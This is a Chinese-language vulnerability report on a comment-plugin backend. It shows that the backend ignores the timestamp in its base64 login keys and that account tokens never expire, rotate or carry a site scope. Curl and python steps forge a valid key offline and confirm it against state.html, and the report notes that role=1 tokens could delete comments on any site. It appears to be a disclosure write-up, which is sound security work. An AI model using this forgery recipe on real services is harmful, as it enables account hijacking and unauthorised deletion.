# 评论后端会话凭据设计缺陷：key 时间戳不校验、账号 token 永不过期且不轮换

## 概述

站点页面内嵌的第三方评论模块（`lgyPl_v2`）使用后端 `https://com1.<hash>.com/com/`（`com2.` 同名同后端）。其登录凭据 `key`（请求参数名 `ck` / `k`）结构为：

```
base64(10 位 Unix 时间戳 + 16 字节账号级固定 token)
```

服务端**只用后 16 字节 token 做身份判定，完全不校验前 10 字节时间戳**。把时间戳改成 `0000000000`（或未来值 `9999999999`）后重新编码，登录态依然成立（`islogin:1`）。且该 16 字节 token 对同一账号**每次登录都不变**、跨 `site_id` 也不变 —— 它是一枚长期有效的静态账号密文，不是一次性会话票据。

同时 `state.html` 的 `id` 参数对权限判定无效（只要非 0 即可），`role` 是账号全局属性。

## 影响

- 凭据一旦泄露（XSS / 日志 / Referer / 共享终端 / 抓包 / CDN 日志）即近乎永久有效，直到该账号 token 被服务端强制重置（重置路径未观察到）。
- 无站点作用域隔离：同一 token 在 `site_id=320` 与 `site_id=999` 下完全相同，一把钥匙通吃该账号在全平台的所有站点。
- `role` 为账号全局属性，任一 `role=1` 站管账号 token 泄露即可直接调 `delete.html` 删除任意站点评论，无需重登或二次验证。
- 可离线构造：伪造只需 `base64(b"0000000000" + token)`，无需知道登录时间、无需任何服务端交互。

## 严重等级

low。会话确实被校验（错/空 token 均 `islogin:0`），token 无法由账号口令推导；缺陷在有效期与作用域而非“无凭据可登录”。拿到 role=1 的 token 后升至 medium。

## 受影响范围

- 后端：`https://com1.<hash>.com/com/`、`https://com2.<hash>.com/com/`（同后端）
- 接口：`state.html`（登录态/角色）、`delete.html`（按 role）、任何以 `ck`/`k` 判身份的接口
- 参数：`ck`（GET）/`k`；`id`
- 对象：该评论平台全部账号与全部 site_id

## 前置

1. 目标页面内嵌该评论模块，能从 HTML 中提取后端基址。
2. **必须用 iPhone UA**，桌面 UA 直接 403：
   `Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1`
3. key 含 `+` / `/`，放查询串必须 URL 编码。

## 复现步骤

### 1. 登录取 key

```bash
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
curl -sS -k -m 25 -A "$UA" -X POST "https://com1.<hash>.com/com/login.html" \
  --data-urlencode "account=<账号>" --data-urlencode "pwd=<口令>" --data "site_id=<site_id>"
```

返回 `{"msg":"success","code":0,"data":{"key":"MTc5NDQwMTg1OWvXi61ogV2HlrHQvGiyoLw"}}`。

### 2. 解码确认结构

```bash
echo 'MTc5NDQwMTg1OWvXi61ogV2HlrHQvGiyoLw' | base64 -d | od -An -tx1
# 31 37 39 34 34 30 31 38 35 39  |  6b d7 8b ad 68 81 5d 87 96 b1 d0 bc 68 b2 a0 bc
# └─ 10 位时间戳 1794401859 ─┘    └────────── 16 字节 token ──────────────┘
```

### 3. 把时间戳替换为 0000000000 后重编码并查询登录态

```bash
python3 -c "import base64;print(base64.b64encode(b'0000000000'+bytes.fromhex('6bd78bad68815d8796b1d0bc68b2a0bc')).decode())"
# MDAwMDAwMDAwMGvXi61ogV2HlrHQvGiyoLw=

curl -sS -k -m 20 -A "$UA" -G "https://com1.<hash>.com/com/state.html" \
  --data-urlencode "ck=MDAwMDAwMDAwMGvXi61ogV2HlrHQvGiyoLw=" --data "id=320"
```

返回 `{"username":"<账号>","role":0,"islogin":1}` —— 时间戳被置 0 仍登录成功。

### 4. 边界反向验证

- `ts=1000000000`（2001 年）→ `islogin:0`
- `ts=9999999999`（未来）→ `islogin:1`
- token 错 / token 空 / 只有时间戳不带 token → 全部 `islogin:0`

即校验对象是 token 而非时间。

### 5. 验证不轮换与无作用域

同一账号再次登录（含换 `site_id=999`）返回的 key 只有时间戳变化、16 字节 token 完全相同。用同一钥匙把 `id` 依次换成 0/1/319/320/321/999：

- `id=0` → `islogin:0`
- `id=1,319,320,321,999` → 均返回同一账号的 `role` 与 `islogin:1`

## 证据（原始回显）

```
--- login
jsonpReturn({"msg":"success","code":0,"data":{"key":"MTc5NDQwMTg1OWvXi61ogV2HlrHQvGiyoLw"}});

--- state id=0
jsonpReturn({"msg":"success","code":0,"data":{"islogin":0}});
--- state id=320
jsonpReturn({"msg":"success","code":0,"data":{"username":"测试乙丙","role":0,"islogin":1}});
--- bad token
jsonpReturn({"msg":"success","code":0,"data":{"islogin":0}});
--- empty token
jsonpReturn({"msg":"success","code":0,"data":{"islogin":0}});
--- timestamp only, no token
jsonpReturn({"msg":"success","code":0,"data":{"islogin":0}});

--- 同一 token 改写时间戳
== MTAwMDAwMDAwMGvXi61ogV2HlrHQvGiyoLw=      (ts=1000000000) → islogin:0
== MDAwMDAwMDAwMGvXi61ogV2HlrHQvGiyoLw=      (ts=0000000000) → islogin:1
```

## 失败常见原因

1. 用桌面 UA → 全站 403。
2. key 未 URL 编码，`+` 被解成空格、`/` 截断。
3. token 抄错或截断（必须完整 16 字节）。
4. `id` 传了 0。
5. 在 com1. 通了却以为 com2. 是另一套 —— 二者同源同后端，行为一致，不必重复试。